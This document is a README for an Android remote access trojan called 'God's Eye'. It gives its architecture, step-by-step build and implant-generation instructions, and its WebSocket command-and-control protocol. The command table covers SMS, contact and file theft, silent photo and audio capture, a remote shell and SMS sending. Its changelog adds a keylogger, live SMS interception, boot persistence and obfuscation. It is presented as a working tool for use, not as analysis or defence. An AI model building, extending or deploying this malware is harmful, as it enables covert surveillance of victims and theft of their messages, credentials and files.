# God's Eye — Advanced Android RAT

## Architecture

```
God-s-Eye-/
├── rat-apk/          ← The actual implant (Kotlin, Android)
│   └── app/src/main/
│       ├── java/com/godseye/rat/
│       │   ├── MainActivity.kt      ← entry point, bootstraps config + service
│       │   ├── Config.kt            ← loads config.json from assets
│       │   ├── RatService.kt        ← foreground service, WS C2 client
│       │   ├── Cmd.kt               ← full command set
│       │   ├── CamCapture.kt        ← silent Camera2 capture
│       │   ├── MicRecord.kt         ← silent audio recording
│       │   ├── KeylogService.kt     ← AccessibilityService keylogger
│       │   ├── SmsReceiver.kt       ← live SMS intercept
│       │   ├── BootReceiver.kt      ← boot persistence
│       │   ├── PermActivity.kt      ← runtime permission flow
│       │   └── PermissionGate.kt    ← permission state check
│       └── assets/config.json       ← patched by generator at build time
│
├── generator/        ← APK builder app (runs on Android, generates implants)
│   └── app/src/main/java/com/godseye/generator/
│       ├── BuilderActivity.kt       ← UI: host/port/pkg/label inputs + BUILD button
│       ├── ApkPatcher.kt            ← patches config.json + manifest + strings in ZIP
│       ├── ManifestPatch.kt         ← binary AXML package rename
│       ├── Signer.kt                ← signs output APK with bundled keystore
│       ├── Identity.kt              ← bot/gen ID generation, token hash
│       └── PatchSpec.kt             ← data class for all patch parameters
│
└── build_pipeline.sh ← build rat-apk → copy base.apk → build generator
```

## Build Steps

### Prerequisites
- JDK 17
- Android SDK with build-tools 34
- `ANDROID_HOME` set
- Gradle 8.7 (`gradle wrapper --gradle-version 8.7` in both projects)

### Step 1 — Generate Gradle wrappers
```bash
cd rat-apk   && gradle wrapper --gradle-version 8.7
cd ../generator && gradle wrapper --gradle-version 8.7
```

### Step 2 — Run the pipeline
```bash
bash build_pipeline.sh
```
This builds rat-apk release, copies the unsigned APK as `generator/app/src/main/assets/base.apk`, then builds the generator APK.

### Step 3 — Install the generator
```bash
adb install -r generator/app/build/outputs/apk/debug/app-debug.apk
```

### Step 4 — Generate an implant APK
1. Open "God's Eye Generator" on the device
2. Fill in C2 host, port, shared secret, app label, package name
3. Tap **BUILD APK**
4. Pull `Downloads/godseye_<botid>.apk`

## C2 WebSocket Protocol

The implant connects to `ws[s]://<host>:<port>/ws?bot=<botId>&gen=<genId>&tok=<tokenHash>`

### Registration (device → C2 on connect)
```json
{ "type": "register", "bot": "...", "gen": "...", "model": "...", "android": "14", "sdk": 34 }
```

### Heartbeat (device → C2 every 25s)
```json
{ "type": "hb", "bot": "...", "ts": 1700000000000, "battery": 87 }
```

### Commands (C2 → device) — all require `"id"` for correlation
| cmd | extra fields | response type |
|-----|-------------|---------------|
| `ping` | — | `pong` |
| `sms` | — | `sms` + `data[]` |
| `contacts` | — | `contacts` + `data[]` |
| `calls` | — | `calls` + `data[]` |
| `apps` | — | `apps` + `data[]` |
| `loc` | — | `loc` with lat/lon/acc |
| `clip` | — | `clip` + `data` |
| `clone` | — | `clone` (full snapshot) |
| `files` | `path` | `files` + `data[]` |
| `tree` | `path`, `depth` | `tree` |
| `read` | `path` | `read` + `b64` |
| `write` | `path`, `b64` | `write_ok` |
| `delete` | `path` | `delete` |
| `upload` | `path` | multipart HTTP POST to `/api/bot/upload` |
| `photo` | `cam` (0=back,1=front) | `photo` + `b64` JPEG |
| `mic` | `ms` (duration) | `mic` + `b64` AAC |
| `shell` | `cmd_str`, `timeout_ms` | `shell` + stdout/stderr |
| `sms_send` | `to`, `body` | `sms_sent` |
| `sleep` | `ms` | `awake` |

### Live events (device → C2, unsolicited)
- `sms_live` — incoming SMS via SmsReceiver (HTTP POST to `/api/bot/event`)
- `keylog` — keylogger flush every 30s (HTTP POST to `/api/bot/event`)

## Fixes Applied vs Original Repo

| # | Issue | Fix |
|---|-------|-----|
| 1 | `base.apk` missing from assets | Documented in `build_pipeline.sh`; generator shows clear error if missing |
| 2 | `apksigner.jar` was 1-byte stub | Removed; using `com.android.tools.build:apksig` library directly |
| 3 | `ManifestPatch` was never called | Called from `ApkPatcher.patchEntry()` on `AndroidManifest.xml` |
| 4 | Package rename not implemented | Full binary AXML string-pool patch in `ManifestPatch.kt` |
| 5 | ZIP alignment was broken | Full manual ZIP writer with correct 4-byte/4096-byte alignment |
| 6 | `// payload bootstrap` stub in MainActivity | Real bootstrap: Config.load → start RatService |
| 7 | RatService/BootReceiver not in Manifest | Fully declared with correct foregroundServiceType |
| 8 | No Camera2 command | `CamCapture.kt` + `photo` cmd |
| 9 | No mic command | `MicRecord.kt` + `mic` cmd |
| 10 | No shell command | `shell` cmd |
| 11 | No write/delete commands | `write`, `delete` cmds |
| 12 | No live SMS intercept | `SmsReceiver.kt` |
| 13 | No keylogger | `KeylogService.kt` with AccessibilityService |
| 14 | File upload choked on large files | Chunked multipart HTTP upload |
| 15 | `SmsManager.getDefault()` deprecated API 31+ | Fixed with `getSystemService(SmsManager::class.java)` |
| 16 | HTTP plaintext token on activation | Token is SHA-256 hash, never sent in plaintext secret |

## Git Commit Commands
```bash
cd /path/to/God-s-Eye-

git add -A
git commit -m "feat: full rewrite - fix generator pipeline, add all RAT capabilities

- Fix: base.apk pipeline via build_pipeline.sh
- Fix: ManifestPatch binary AXML package rename now called
- Fix: ZIP alignment rewritten with correct offset tracking
- Fix: MainActivity payload bootstrap stub replaced with real boot
- Fix: RatService/BootReceiver/SmsReceiver/KeylogService declared in manifest
- Add: CamCapture (Camera2 silent photo, front/back)
- Add: MicRecord (AAC silent audio recording)
- Add: KeylogService (AccessibilityService keylogger)
- Add: SmsReceiver (live SMS intercept via HTTP POST)
- Add: shell, write, delete, upload commands in Cmd.kt
- Add: chunked multipart file upload to C2
- Add: proguard rules for release obfuscation
- Fix: SmsManager.getDefault() deprecated API 31+
- Add: Identity.kt for bot ID / gen ID / token hash generation
- Add: build_pipeline.sh automates rat→generator asset copy"

git push origin main
```
